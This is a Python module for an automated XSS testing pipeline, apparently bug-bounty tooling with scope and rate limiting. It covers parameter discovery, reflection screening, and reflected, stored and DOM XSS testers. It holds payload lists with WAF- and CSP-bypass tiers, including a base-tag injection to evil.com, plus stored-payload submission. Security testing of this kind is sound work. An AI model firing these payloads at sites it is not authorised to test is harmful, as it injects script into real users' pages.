#!/usr/bin/env python3
"""
XSS Framework — Comprehensive integrated XSS testing pipeline.

Phases:
  1. Parameter Discovery   — JS extraction, param fuzzing, WayBack URLs
  2. Screening             — Reflection check + sink proximity ranking
  3. Tiered Testing        — Reflected (A), Stored (B), DOM (C)
  4. Adaptive Bypass       — WAF-aware payload mutation
  5. Reporting             — JSON + Markdown output

Usage:
  python3 xss_framework.py --target "https://target.com/search?q=test" --program myprog
  python3 xss_framework.py --target "https://target.com" --mode dom --program myprog
  python3 xss_framework.py --target "https://target.com/search?q=test" --mode discover
  python3 xss_framework.py --target "https://target.com" --stored-url "https://target.com/comments"

Exit codes: 0 findings, 1 none, 2 the target never answered so nothing was measured, 3 no findings but part of it
got no answer (`partial_sources` in the report says which).
"""

from __future__ import annotations

import argparse
import asyncio
import html
import json
import re
import subprocess
import sys
import time
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from html.parser import HTMLParser
from pathlib import Path
from typing import Any, Callable, Optional
from urllib.parse import (
    parse_qs, parse_qsl, urlencode, urljoin, urlparse, urlsplit, urlunsplit,
)
from uuid import uuid4

# Support both `python -m agents.xss_framework` and the documented direct script
# invocation without falling back to top-level imports that break Attempts.
if __package__ in (None, ""):
    sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

import httpx
try:
    from agents.scope_validator import ScopeValidator
    from agents.rate_limiter import (
        RateLimiter,
        DEFAULT_TARGET_RPS,
        DEFAULT_PAYLOAD_RPS,
        create_api_limiter,
    )
    from agents.attempts import (
        append_attempt,
        new_attempt_run_id,
        resolve_attempts_path,
        utc_timestamp,
    )
except ImportError:
    from scope_validator import ScopeValidator
    try:
        from rate_limiter import (
            RateLimiter,
            DEFAULT_TARGET_RPS,
            DEFAULT_PAYLOAD_RPS,
            create_api_limiter,
        )
    except ImportError:
        RateLimiter = None
        create_api_limiter = None
        DEFAULT_TARGET_RPS = 15.0
        DEFAULT_PAYLOAD_RPS = 15.0
    from attempts import (
        append_attempt,
        new_attempt_run_id,
        resolve_attempts_path,
        utc_timestamp,
    )

try:
    from bs4 import BeautifulSoup
    _HAS_BS4 = True
except ImportError:
    _HAS_BS4 = False

try:
    from playwright.sync_api import sync_playwright
    _HAS_PLAYWRIGHT = True
except ImportError:
    _HAS_PLAYWRIGHT = False

try:
    from xss_bypasses_advanced import get_all_bypass_payloads
    _HAS_BYPASSES = True
except ImportError:
    _HAS_BYPASSES = False

try:
    from browser_block_fix import BrowserBlockFix
    _HAS_BROWSER_BYPASS = True
except ImportError:
    _HAS_BROWSER_BYPASS = False


# ---------------------------------------------------------------------------
# BrowserBlockFix → httpx-compatible adapter
# ---------------------------------------------------------------------------

class _BBFResponse:
    """Wraps BrowserBlockFix dict response to look like httpx.Response."""

    def __init__(self, data: dict):
        self._data = data
        self.text = data.get("content", "")
        self.status_code = data.get("status", 0)

    def raise_for_status(self) -> None:
        if self.status_code >= 400:
            raise Exception(f"HTTP {self.status_code}")

    def json(self):
        return json.loads(self.text)


class _BBFSession:
    """Drop-in httpx.Client replacement backed by BrowserBlockFix.

    Passed as ``session`` to ParameterDiscovery, XSSScreener, etc. so
    they transparently use curl-first / browser-fallback without change.
    """

    def __init__(self, bbf: "BrowserBlockFix"):
        self._bbf = bbf

    def get(self, url: str, **kwargs) -> _BBFResponse:
        return _BBFResponse(self._bbf.get(url))

    def post(self, url: str, **kwargs) -> _BBFResponse:
        return _BBFResponse(
            self._bbf.post(url, data=kwargs.get("data"), json=kwargs.get("json"))
        )

    def close(self) -> None:
        self._bbf.done()


# ---------------------------------------------------------------------------
# Data models
# ---------------------------------------------------------------------------

@dataclass
class DiscoveredParam:
    name: str
    source: str          # "url", "js", "wayback", "fuzz", "form"
    example_value: str = ""
    url: str = ""
    priority: int = 0    # higher = test first


@dataclass
class ScreenResult:
    param: str
    url: str
    reflected: bool
    context: str         # "html_body", "html_attr", "js_string", "js_template", "url_param", "comment", "none"
    location: str        # where in the response the marker appeared
    near_sink: bool
    priority: str        # "HIGH", "MED", "LOW"


@dataclass
class XSSFinding:
    type: str            # "reflected", "stored", "dom"
    url: str
    param: str
    payload: str
    context: str
    sink: str
    poc: str
    severity: str        # "P1", "P2", "P3"
    bypass_tier: str
    evidence: str
    confirmed: bool = False  # True if browser-verified execution
    browser_check: str = ""  # why browser verification could not decide; empty when it ran or wasn't asked for


# ---------------------------------------------------------------------------
# Phase 1: Parameter Discovery
# ---------------------------------------------------------------------------

COMMON_PARAMS_WORDLIST = [
    "q", "s", "search", "query", "keyword", "term", "find", "text",
    "id", "uid", "user", "username", "name", "email",
    "url", "redirect", "return", "next", "back", "goto", "redir",
    "page", "p", "pg", "num", "offset", "limit", "start",
    "sort", "order", "dir", "asc", "desc",
    "filter", "type", "cat", "category", "tag", "topic",
    "lang", "locale", "currency",
    "ref", "referrer", "source", "from", "to",
    "token", "key", "api_key", "access_token",
    "callback", "jsonp", "format", "output",
    "action", "method", "op", "cmd", "exec",
    "file", "path", "dir", "folder", "include",
    "msg", "message", "content", "body", "data",
    "title", "subject", "description", "comment",
    "debug", "test", "dev", "preview",
]

JS_PARAM_PATTERN = re.compile(
    r"""(?:
        [?&]([a-zA-Z_][a-zA-Z0-9_\-]*)=   # URL query string
        |
        ['"]([a-zA-Z_][a-zA-Z0-9_\-]{1,40})['"]\s*:   # JSON key or object
        |
        (?:getParameter|get|params)\(['"]([a-zA-Z_][a-zA-Z0-9_\-]{1,40})['"]\)  # API calls
        |
        URLSearchParams[^;]*\.get\(['"]([a-zA-Z_][a-zA-Z0-9_\-]{1,40})['"]\)
    )""",
    re.VERBOSE,
)

WAYBACK_API = "https://web.archive.org/cdx/search/cdx"
# CDX blocks per page. Pages bound one response's size; every page is read, so
# this bounds memory per request, not how many archived URLs the phase sees.
WAYBACK_PAGE_SIZE = 5
# Row budget for the single-request fallback used when the CDX pagination API
# does not answer. A bounded partial result is reported as partial.
WAYBACK_FALLBACK_ROWS = 50_000


def _build_pacer(rate_limit: float, burst: int | None = None):
    """Rate limiter for one request loop, or None when it cannot be imported.

    The limiter is preferred over a bare sleep: it carries 429/Retry-After
    backoff and a per-host bucket, which `SCRIPT_POLICY.md` requires of a loop
    that no longer has a count cap.
    """
    if RateLimiter is None:
        return None
    return RateLimiter(
        requests_per_second=rate_limit,
        burst=burst if burst is not None else max(2, int(rate_limit * 2)),
    )


def _host_of(url: str) -> str:
    try:
        return urlsplit(url).netloc or url
    except ValueError:
        return url


class _PacedPhase:
    """Pace and 429 adaptation for a phase that sends requests.

    Every phase paces at its own rate: reading the app and payload-bearing
    phases share the host ceiling by default (`DEFAULT_PAYLOAD_RPS`); a caller
    can pass a lower rate for fragile flows. The limiter carries the backoff, so
    a phase that throttles slows down instead of continuing into a block.
    """

    def _init_pace(self, rate_limit: float) -> None:
        """Set this phase's pace. Only private attributes: a public one here
        would be a base initializer assigning a name its subclass overwrites."""
        self._pace_rate = rate_limit
        self._delay = 1.0 / max(rate_limit, 0.1)
        self._limiter = _build_pacer(rate_limit)

    def _pace(self, url: str = "") -> None:
        if self._limiter is None:
            time.sleep(self._delay)
            return
        if url:
            self._limiter.wait_for_host(_host_of(url))
        else:
            self._limiter.wait()

    def _observe(self, response) -> None:
        """Let a 429/Retry-After slow the loop instead of hammering on."""
        if self._limiter is not None:
            self._limiter.adapt_to_response(response)


class ParameterDiscovery(_PacedPhase):
    """Phase 1: Discover all injectable parameters for a target."""

    def __init__(
        self,
        session: httpx.Client,
        verbose: bool = False,
        rate_limit: float = DEFAULT_TARGET_RPS,
    ):
        self.session = session
        self.verbose = verbose
        # Discovery is paced, not truncated: every discovered script and every
        # wordlist entry is requested, at the configured requests per second.
        self.rate_limit = rate_limit
        self._init_pace(rate_limit)
        # Set when a discovery source could not be read in full, so the caller
        # can tell a thin result from an exhausted one.
        self.partial_sources: list[str] = []
        self.answered = 0
        # web.archive.org is a third-party API with its own published rate, so
        # it is paced by the provider table and not by the target's ceiling.
        self._archive_limiter = (
            create_api_limiter("web.archive.org") if create_api_limiter is not None else None
        )

    def _pace_archive(self) -> None:
        if self._archive_limiter is not None:
            self._archive_limiter.wait()
            return
        self._pace(WAYBACK_API)

    def _observe_archive(self, response) -> None:
        if self._archive_limiter is not None:
            self._archive_limiter.adapt_to_response(response)

    def run(self, target: str) -> list[DiscoveredParam]:
        params: list[DiscoveredParam] = []

        # Pull params already in the URL
        params.extend(self._from_url(target))

        # Extract from JS files
        params.extend(self._extract_from_js(target))

        # WayBack Machine historical URLs
        params.extend(self._fetch_wayback(target))

        # Fuzz for hidden params
        params.extend(self._fuzz_params(target))

        return self._dedupe_and_rank(params)

    def _from_url(self, target: str) -> list[DiscoveredParam]:
        split = urlsplit(target)
        parsed = parse_qs(split.query, keep_blank_values=True)
        result = []
        for name, values in parsed.items():
            result.append(DiscoveredParam(
                name=name,
                source="url",
                example_value=values[0] if values else "",
                url=target,
                priority=10,
            ))
        return result

    def _extract_from_js(self, target: str) -> list[DiscoveredParam]:
        found: list[DiscoveredParam] = []
        self._pace(target)
        try:
            resp = self.session.get(target, timeout=15)
            self._observe(resp)
            resp.raise_for_status()
        except Exception as exc:
            self.partial_sources.append(f"js:page ({_fetch_problem(exc)})")
            return found
        self.answered += 1

        script_urls = self._get_script_urls(resp.text, target)
        js_contents = [resp.text]  # Also scan inline scripts in HTML

        for url in script_urls:
            self._pace(url)
            try:
                js_resp = self.session.get(url, timeout=10)
                self._observe(js_resp)
                js_resp.raise_for_status()
                js_contents.append(js_resp.text)
            except Exception as exc:
                self.partial_sources.append(f"js:script {url} ({_fetch_problem(exc)})")

        for content in js_contents:
            for match in JS_PARAM_PATTERN.finditer(content):
                name = next((g for g in match.groups() if g), None)
                if name and 1 < len(name) < 40:
                    found.append(DiscoveredParam(
                        name=name,
                        source="js",
                        url=target,
                        priority=6,
                    ))

        return found

    def _wayback_query(self, domain: str) -> dict[str, str]:
        return {
            "url": f"{domain}/*",
            "output": "json",
            "fl": "original",
            "collapse": "urlkey",
            "filter": "statuscode:200",
        }

    def _wayback_page_count(self, domain: str) -> int | None:
        """Page count from the CDX pagination API, or None when unavailable."""
        try:
            self._pace_archive()
            resp = self.session.get(
                WAYBACK_API,
                params=self._wayback_query(domain) | {
                    "showNumPages": "true",
                    "pageSize": str(WAYBACK_PAGE_SIZE),
                },
                timeout=20,
            )
            self._observe_archive(resp)
            resp.raise_for_status()
            return max(0, int(resp.text.strip()))
        except Exception:
            return None

    def _wayback_rows(self, domain: str, params: dict[str, str]) -> list:
        self._pace_archive()
        resp = self.session.get(WAYBACK_API, params=params, timeout=20)
        self._observe_archive(resp)
        resp.raise_for_status()
        data = resp.json()
        return data[1:] if data else []  # row 0 is the header

    def _fetch_wayback(self, target: str) -> list[DiscoveredParam]:
        """Read the whole archived index for the host, one bounded page at a time.

        Every page is read, so no archived URL is dropped; `pageSize` bounds one
        response instead. A page that fails is reported, never silently folded
        into a smaller result.
        """
        found: list[DiscoveredParam] = []
        parsed = urlparse(target)
        domain = parsed.netloc
        if not domain:
            return found

        pages = self._wayback_page_count(domain)
        if not pages:
            # Either the pagination API did not answer, or it answered zero.
            # Zero is not evidence of an empty archive -- CDX computes the page
            # count off a secondary index that can lag or be unavailable -- so
            # both cases take one bounded request and say the view is partial.
            requests = [self._wayback_query(domain) | {"limit": str(WAYBACK_FALLBACK_ROWS)}]
            reason = "zero-pages" if pages == 0 else "pagination-unavailable"
            self.partial_sources.append(f"wayback:{reason}")
            print(
                f"  [wayback] WARNING: CDX pagination {reason}; reading at most "
                f"{WAYBACK_FALLBACK_ROWS} rows — archive view is partial"
            )
        else:
            requests = [
                self._wayback_query(domain) | {"page": str(index), "pageSize": str(WAYBACK_PAGE_SIZE)}
                for index in range(pages)
            ]

        rows: list = []
        for index, params in enumerate(requests):
            try:
                rows.extend(self._wayback_rows(domain, params))
            except Exception as exc:
                self.partial_sources.append(f"wayback:page-{index}")
                print(f"  [wayback] WARNING: page {index} failed ({exc}); archive view is partial")

        for row in rows:
            url = row[0] if isinstance(row, list) else row
            split = urlsplit(url)
            for name, values in parse_qs(split.query).items():
                found.append(DiscoveredParam(
                    name=name,
                    source="wayback",
                    example_value=values[0] if values else "",
                    url=url,
                    priority=7,
                ))

        if self.verbose:
            pages_read = len(requests) - len([s for s in self.partial_sources if s.startswith("wayback:page-")])
            print(f"  [wayback] found {len(found)} params from {pages_read} of {len(requests)} page(s)")
        return found

    def _fuzz_params(self, target: str) -> list[DiscoveredParam]:
        """Fuzz for hidden params using a wordlist and reflection check."""
        found: list[DiscoveredParam] = []
        marker = f"FUZZ{uuid4().hex[:8]}"
        base = _strip_query(target)
        failed: list[str] = []

        for word in COMMON_PARAMS_WORDLIST:
            self._pace(base)
            try:
                url = f"{base}?{word}={marker}"
                resp = self.session.get(url, timeout=8)
                self._observe(resp)
                if marker in resp.text:
                    found.append(DiscoveredParam(
                        name=word,
                        source="fuzz",
                        example_value=marker,
                        url=url,
                        priority=8,
                    ))
                    if self.verbose:
                        print(f"  [fuzz] reflected param: {word}")
            except Exception as exc:
                failed.append(_fetch_problem(exc))

        if failed:
            self.partial_sources.append(
                f"fuzz:{len(failed)} of {len(COMMON_PARAMS_WORDLIST)} parameter names ({failed[-1]})")
        return found

    def _get_script_urls(self, html_text: str, base_url: str) -> list[str]:
        if _HAS_BS4:
            soup = BeautifulSoup(html_text, "html.parser")
            return [
                urljoin(base_url, tag["src"])
                for tag in soup.find_all("script", src=True)
            ]
        return [
            urljoin(base_url, m.group(1))
            for m in re.finditer(r'<script[^>]+src=["\']([^"\']+)["\']', html_text, re.I)
        ]

    def _dedupe_and_rank(self, params: list[DiscoveredParam]) -> list[DiscoveredParam]:
        seen: dict[tuple[str, str, str, str, tuple[tuple[str, str], ...]], DiscoveredParam] = {}
        for p in params:
            route = urlsplit(p.url)
            # The injected value varies, but other query fields can select a
            # different renderer (e.g. view=html versus view=json).
            mode = tuple(sorted((k, v) for k, v in parse_qsl(route.query, keep_blank_values=True) if k != p.name))
            key = (route.scheme, route.netloc, route.path, p.name, mode)
            if key not in seen or p.priority > seen[key].priority:
                seen[key] = p
        return sorted(seen.values(), key=lambda x: x.priority, reverse=True)


# ---------------------------------------------------------------------------
# Phase 2: Screening
# ---------------------------------------------------------------------------

DANGEROUS_SINKS = [
    "innerHTML", "outerHTML", "document.write", "document.writeln",
    "eval(", "Function(", "setTimeout(", "setInterval(",
    "location.href", "location.assign", "location.replace",
    "dangerouslySetInnerHTML", "ng-bind-html", "v-html",
]


class XSSScreener(_PacedPhase):
    """Phase 2: Fast screening to find parameters worth testing."""

    def __init__(self, session: httpx.Client, rate_limit: float = DEFAULT_PAYLOAD_RPS):
        self.session = session
        self._init_pace(rate_limit)
        self.answered = 0
        self.partial_sources: list[str] = []

    def screen(self, target: str, params: list[DiscoveredParam]) -> list[ScreenResult]:
        candidates: list[ScreenResult] = []
        try:
            baseline_html = self._fetch(target)
        except Exception as exc:
            self.partial_sources.append(f"screen:baseline page ({_fetch_problem(exc)})")
            baseline_html = ""

        for param in params:
            marker = f"XSS{uuid4().hex[:10].upper()}"
            result = self._test_reflection(param.url or target, param.name, marker, baseline_html)
            if result:
                candidates.append(result)

        return sorted(candidates, key=lambda r: (r.priority == "HIGH", r.near_sink), reverse=True)

    def _test_reflection(
        self,
        target: str,
        param: str,
        marker: str,
        baseline_html: str,
    ) -> Optional[ScreenResult]:
        url = _inject_param(target, param, marker)
        self._pace(url)
        try:
            resp = self.session.get(url, timeout=12)
            self._observe(resp)
        except Exception as exc:
            self.partial_sources.append(f"screen:{param} ({_fetch_problem(exc)})")
            return None

        body = resp.text
        if _is_blocked(resp.status_code, body):
            self.partial_sources.append(f"screen:{param} (blocked, HTTP {resp.status_code})")
        else:
            self.answered += 1
        if marker not in body and html.unescape(body).find(marker) == -1:
            return ScreenResult(
                param=param,
                url=url,
                reflected=False,
                context="none",
                location="",
                near_sink=False,
                priority="LOW",
            )

        context = self._detect_context(body, marker)
        near = self._near_sink(body)
        priority = "HIGH" if (near or context in ("js_string", "js_template", "html_attr")) else "MED"
        location = self._find_location(body, marker)

        return ScreenResult(
            param=param,
            url=url,
            reflected=True,
            context=context,
            location=location,
            near_sink=near,
            priority=priority,
        )

    def _detect_context(self, body: str, marker: str) -> str:
        idx = body.find(marker)
        if idx == -1:
            return "none"
        lower = body.lower()
        script_start = lower.rfind("<script", 0, idx)
        comment_start = body.rfind("<!--", 0, idx)
        if script_start > comment_start and comment_start > body.rfind("-->", 0, idx):
            return "comment"
        if script_start > lower.rfind("</script", 0, idx) and ">" in body[script_start:idx]:
            prefix = body[body.find(">", script_start) + 1:idx]
            return "js_template" if prefix.count("`") % 2 else "js_string"
        if body.rfind("<!--", 0, idx) > body.rfind("-->", 0, idx):
            return "comment"
        tag_start = body.rfind("<", 0, idx)
        if tag_start > body.rfind(">", 0, idx):
            tag_end = body.find(">", idx)
            if tag_end != -1:
                tag = body[tag_start:tag_end + 1]
                for match in re.finditer(r"([\w-]+)\s*=\s*(?:\"[^\"]*\"|'[^']*'|[^\s>]+)", tag, re.S):
                    if match.start() <= idx - tag_start < match.end():
                        return "url_param" if match.group(1).lower() in {"href", "src", "action", "formaction", "data", "poster"} else "html_attr"
        return "html_body"

    def _near_sink(self, body: str) -> bool:
        return any(sink.lower() in body.lower() for sink in DANGEROUS_SINKS)

    def _find_location(self, body: str, marker: str) -> str:
        idx = body.find(marker)
        if idx == -1:
            return ""
        return body[max(0, idx - 60):idx + len(marker) + 60].replace("\n", " ").strip()

    def _fetch(self, url: str) -> str:
        self._pace(url)
        resp = self.session.get(url, timeout=12)
        self._observe(resp)
        return resp.text


# ---------------------------------------------------------------------------
# Phase 3A: Reflected XSS Tester
# ---------------------------------------------------------------------------

REFLECTED_PAYLOADS: dict[str, list[str]] = {
    "standard": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<body onload=alert(1)>",
        "<iframe src=javascript:alert(1)>",
    ],
    "encoding": [
        "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
        "<svg onload=alert&#40;1&#41;>",
        "%3Cimg%20src=x%20onerror=alert%281%29%3E",
        "<img src=x onerror=\u0061lert(1)>",
        "&#60;script&#62;alert(1)&#60;/script&#62;",
    ],
    "alternative_tags": [
        "<math><mi>x</mi><mglyph><style></style><img src=x onerror=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<svg><animate onbegin=alert(1)>",
        "<video src=x onerror=alert(1)>",
        "<audio src=x onerror=alert(1)>",
        "<input autofocus onfocus=alert(1)>",
        "<select autofocus onfocus=alert(1)>",
        "<textarea autofocus onfocus=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<object data=javascript:alert(1)>",
    ],
    "attribute_break": [
        '" onmouseover="alert(1)" x="',
        "' onfocus='alert(1)' x='",
        '" autofocus onfocus="alert(1)"',
        "javascript:alert(1)",
        '" style="animation-name:slidein" onanimationstart="alert(1)" x="',
    ],
    "js_break": [
        "';alert(1)//",
        '";alert(1)//',
        "`${alert(1)}`",
        "</script><script>alert(1)</script>",
        "\\';alert(1)//",
        "'-alert(1)-'",
        '"-alert(1)-"',
    ],
    "hpp": [
        "alert(1)&x=ignored",
        "<img src=x&q=onerror=alert(1)>",
    ],
    "mutation": [
        '<noscript><p title="</noscript><img src=x onerror=alert(1)>',
        "<svg><style><img src=x onerror=alert(1)>",
        "<math><mtext></mtext><mglyph><style></math><img src=x onerror=alert(1)>",
        "<table><td><form><input></table><img src=x onerror=alert(1)>",
    ],
    "no_parens": [
        "<img src=x onerror=alert`1`>",
        "<svg onload=alert`1`>",
        "<img src=x onerror=alert`${document.domain}`>",
    ],
    "template_literal": [
        "${alert(1)}",
        "{{constructor.constructor('alert(1)')()}}",
        "#{alert(1)}",
    ],
    "csp_bypass": [
        "<script src=//cdn.jsdelivr.net/npm/angular></script><div ng-app ng-csp><div ng-include='\"data:,alert(1)\"'></div></div>",
        "<link rel=import href='data:text/html,<script>alert(1)</script>'>",
        "<base href=//evil.com/>",
    ],
}


class ReflectedTester(_PacedPhase):
    """Phase 3A: Test for Reflected XSS."""

    TIERS = ["standard", "encoding", "alternative_tags", "attribute_break",
             "js_break", "hpp", "mutation", "no_parens", "template_literal", "csp_bypass"]

    def __init__(
        self,
        session: httpx.Client,
        rate_limit: float = DEFAULT_PAYLOAD_RPS,
        attempt_recorder: Callable[[dict[str, Any]], None] | None = None,
    ):
        self.session = session
        self._init_pace(rate_limit)
        self._attempt_recorder = attempt_recorder
        self.partial_sources: list[str] = []

    def test(self, target: str, screen_result: ScreenResult) -> list[XSSFinding]:
        findings: list[XSSFinding] = []
        for tier in self.TIERS:
            for payload in REFLECTED_PAYLOADS.get(tier, []):
                result = self._send(screen_result.url or target, screen_result.param, payload)
                self._record_probe(tier, payload, screen_result, result)

                if result["reflected_intact"] and not result["blocked"] and not result["inert_echo"]:
                    findings.append(XSSFinding(
                        type="reflected",
                        url=result["url"],
                        param=screen_result.param,
                        payload=payload,
                        context=screen_result.context,
                        sink="reflection",
                        poc=result["url"],
                        severity=self._severity(tier, screen_result),
                        bypass_tier=tier,
                        evidence=result["evidence"],
                        confirmed=result["executed"],
                    ))
                    return findings  # Found one, stop

        return findings

    def _record_probe(
        self,
        tier: str,
        payload: str,
        screen_result: ScreenResult,
        result: dict[str, Any],
    ) -> None:
        if self._attempt_recorder is None:
            return
        if result["blocked"]:
            outcome, stop_reason = "blocked", "response_blocked"
        elif result["reflected_intact"]:
            outcome, stop_reason = "reflected_intact", "payload_reflected_intact"
        else:
            outcome, stop_reason = "not_reflected", "payload_did_not_reflect_intact"
        self._attempt_recorder(
            {
                "event_type": "probe",
                "vuln_class": "xss",
                "target": result["url"],
                "outcome": outcome,
                "stop_reason": stop_reason,
                "payload": payload,
                "payload_family": tier,
                "param": screen_result.param,
                "context": screen_result.context,
                "http_status": result.get("status"),
            }
        )

    def _send(self, target: str, param: str, payload: str) -> dict:
        url = _inject_param(target, param, payload)
        self._pace(url)
        try:
            resp = self.session.get(url, timeout=12)
            self._observe(resp)
        except Exception as exc:
            self.partial_sources.append(f"reflected:payload in {param} ({_fetch_problem(exc)})")
            return _empty_result(url, str(exc))

        body = resp.text
        blocked = _is_blocked(resp.status_code, body)
        reflected_intact = payload in body
        inert_echo = reflected_intact and _only_in_inert_contexts(body, payload)
        executed = False  # Only verify_with_browser can observe execution.

        evidence = _snippet(body, payload)
        return {
            "url": url,
            "blocked": blocked,
            "reflected_intact": reflected_intact,
            "inert_echo": inert_echo,
            "executed": executed,
            "evidence": evidence,
            "status": resp.status_code,
        }

    def _severity(self, tier: str, screen: ScreenResult) -> str:
        if screen.context in ("js_string", "js_template"):
            return "P1"
        if tier in ("standard", "alternative_tags"):
            return "P2"
        return "P2"

    def get_bypass_payloads(self, base_payload: str = "alert(1)") -> dict[str, list[str]]:
        """Get advanced bypass payloads organized by category.
        
        Returns bypass payloads from xss_bypasses_advanced module.
        """
        if not _HAS_BYPASSES:
            return {}
        
        try:
            return get_all_bypass_payloads(f"<{base_payload}>")
        except Exception as exc:
            print(f"  [warn] extra bypass payloads are unavailable: {type(exc).__name__}: {exc}")
            return {}


# ---------------------------------------------------------------------------
# Phase 3B: Stored XSS Tester
# ---------------------------------------------------------------------------

STORED_PAYLOADS = [
    "<script>alert('STORED_{TOKEN}')</script>",
    "<img src=x onerror=alert('STORED_{TOKEN}')>",
    "<svg onload=alert('STORED_{TOKEN}')>",
    "<details open ontoggle=alert('STORED_{TOKEN}')>",
    '"><img src=x onerror=alert(\'STORED_{TOKEN}\')>',
    "';alert('STORED_{TOKEN}')//",
]


class StoredTester(_PacedPhase):
    """Phase 3B: Two-phase stored XSS test — submit then find render location."""

    def __init__(self, session: httpx.Client, rate_limit: float = DEFAULT_PAYLOAD_RPS):
        self.session = session
        self._init_pace(rate_limit)
        self.partial_sources: list[str] = []

    def test(
        self,
        submit_url: str,
        render_urls: list[str],
        param: str,
    ) -> list[XSSFinding]:
        findings: list[XSSFinding] = []
        token = uuid4().hex[:8].upper()

        # Phase 1: Confirm storage
        if not self._submit(submit_url, param, f"STOREDTEST_{token}"):
            return findings

        time.sleep(2)  # Wait for persistence

        # Phase 2: Find render locations
        render_locations = self._find_render(render_urls, f"STOREDTEST_{token}")
        if not render_locations:
            return findings

        # Phase 3: Escalate with real payloads
        for payload_tmpl in STORED_PAYLOADS:
            payload = payload_tmpl.replace("{TOKEN}", token)
            if self._submit(submit_url, param, payload):
                time.sleep(1)
                for loc in render_locations:
                    result = self._check_execution(loc, payload, token)
                    if result["reflected"] or result["executed"]:
                        findings.append(XSSFinding(
                            type="stored",
                            url=loc,
                            param=param,
                            payload=payload,
                            context="stored",
                            sink="innerHTML / render",
                            poc=loc,
                            severity="P1",
                            bypass_tier="stored",
                            evidence=result["evidence"],
                            confirmed=result["executed"],
                        ))
                        return findings

        return findings

    def _submit(self, url: str, param: str, value: str) -> bool:
        test_url = _inject_param(url, param, value)
        self._pace(test_url)
        try:
            resp = self.session.get(test_url, timeout=12)
            self._observe(resp)
            return resp.status_code < 500
        except Exception as exc:
            self.partial_sources.append(f"stored:submit {param} ({_fetch_problem(exc)})")
            return False

    def _find_render(self, render_urls: list[str], token: str) -> list[str]:
        found = []
        for url in render_urls:
            self._pace(url)
            try:
                resp = self.session.get(url, timeout=12)
                self._observe(resp)
                if token in resp.text:
                    found.append(url)
            except Exception as exc:
                self.partial_sources.append(f"stored:render page {url} ({_fetch_problem(exc)})")
        return found

    def _check_execution(self, url: str, payload: str, token: str) -> dict:
        self._pace(url)
        try:
            resp = self.session.get(url, timeout=12)
            self._observe(resp)
            body = resp.text
            reflected = payload in body
            executed = False  # Raw HTTP response is not browser execution.
            return {"reflected": reflected, "executed": executed, "evidence": _snippet(body, token)}
        except Exception as exc:
            self.partial_sources.append(f"stored:payload check on {url} ({_fetch_problem(exc)})")
            return {"reflected": False, "executed": False, "evidence": ""}


# ---------------------------------------------------------------------------
# Phase 3C: DOM XSS Analyzer
# ---------------------------------------------------------------------------

DOM_SOURCES = [
    r"location\.href",
    r"location\.hash",
    r"location\.search",
    r"location\.pathname",
    r"document\.URL",
    r"document\.documentURI",
    r"document\.cookie",
    r"document\.referrer",
    r"window\.name",
    r"history\.pushState",
    r"URLSearchParams",
    r"\.getAttribute\(",
    r"postMessage",
]

DOM_SINKS = [
    r"innerHTML\s*=",
    r"outerHTML\s*=",
    r"document\.write\(",
    r"document\.writeln\(",
    r"\beval\(",
    r"new\s+Function\(",
    r"setTimeout\(\s*[\"'`]",
    r"setInterval\(\s*[\"'`]",
    r"location\s*=\s*",
    r"location\.href\s*=",
    r"location\.assign\(",
    r"location\.replace\(",
    r"\.src\s*=",
    r"\.href\s*=",
    r"insertAdjacentHTML\(",
    r"\.setAttribute\(\s*[\"']on",
    r"jQuery\s*\(\s*[\"']",
    r"\$\s*\(\s*[\"']",
]

DOM_PAYLOADS_BY_SINK = {
    "innerHTML": "#<img src=x onerror=alert(document.domain)>",
    "document.write": "#<script>alert(document.domain)</script>",
    "eval": "#alert(document.domain)",
    "location": "javascript:alert(document.domain)",
    "src": "javascript:alert(document.domain)",
    "href": "javascript:alert(document.domain)",
    "default": "#<img src=x onerror=alert(document.domain)>",
}


class DOMTester(_PacedPhase):
    """Phase 3C: Analyze JS source-to-sink chains and test DOM XSS.

    Read-only: it fetches the page and its JS and builds PoC strings, so it
    paces at the host ceiling rather than the payload rate.
    """

    def __init__(self, session: httpx.Client, rate_limit: float = DEFAULT_TARGET_RPS):
        self.session = session
        self._source_re = [re.compile(p) for p in DOM_SOURCES]
        self._sink_re = [re.compile(p) for p in DOM_SINKS]
        self._init_pace(rate_limit)
        self.answered = 0
        self.partial_sources: list[str] = []

    def analyze(self, target: str) -> list[XSSFinding]:
        findings: list[XSSFinding] = []

        self._pace(target)
        try:
            resp = self.session.get(target, timeout=15)
            self._observe(resp)
            resp.raise_for_status()
            if _is_blocked(resp.status_code, resp.text):
                raise RuntimeError("block page")
        except Exception as exc:
            self.partial_sources.append(f"dom:page ({_fetch_problem(exc)})")
            return findings
        self.answered += 1

        js_files = self._collect_js(resp.text, target)
        js_contents: list[tuple[str, str]] = [("inline", resp.text)]

        for url in js_files:
            self._pace(url)
            try:
                js_resp = self.session.get(url, timeout=10)
                self._observe(js_resp)
                js_resp.raise_for_status()
                js_contents.append((url, js_resp.text))
            except Exception as exc:
                self.partial_sources.append(f"dom:script {url} ({_fetch_problem(exc)})")

        for js_url, content in js_contents:
            chains = self._find_chains(content)
            for source, sink in chains:
                payload = self._payload_for_sink(sink)
                findings.append(XSSFinding(
                    type="dom",
                    url=target,
                    param=source,
                    payload=payload,
                    context="dom_source_to_sink",
                    sink=sink,
                    poc=f"{target}{payload}",
                    severity=self._dom_severity(sink),
                    bypass_tier="dom_analysis",
                    evidence=f"Source: {source} → Sink: {sink} in {js_url}",
                ))

        return self._dedupe(findings)

    def _find_chains(self, js: str) -> list[tuple[str, str]]:
        """Find all (source, sink) pairs present in the same JS file."""
        chains: list[tuple[str, str]] = []
        found_sources = [
            DOM_SOURCES[i]
            for i, pattern in enumerate(self._source_re)
            if pattern.search(js)
        ]
        found_sinks = [
            DOM_SINKS[i]
            for i, pattern in enumerate(self._sink_re)
            if pattern.search(js)
        ]
        for src in found_sources:
            for sink in found_sinks:
                chains.append((src, sink))
        return chains

    def _collect_js(self, html_text: str, base_url: str) -> list[str]:
        if _HAS_BS4:
            soup = BeautifulSoup(html_text, "html.parser")
            return [urljoin(base_url, tag["src"]) for tag in soup.find_all("script", src=True)]
        return [
            urljoin(base_url, m.group(1))
            for m in re.finditer(r'<script[^>]+src=["\']([^"\']+)["\']', html_text, re.I)
        ]

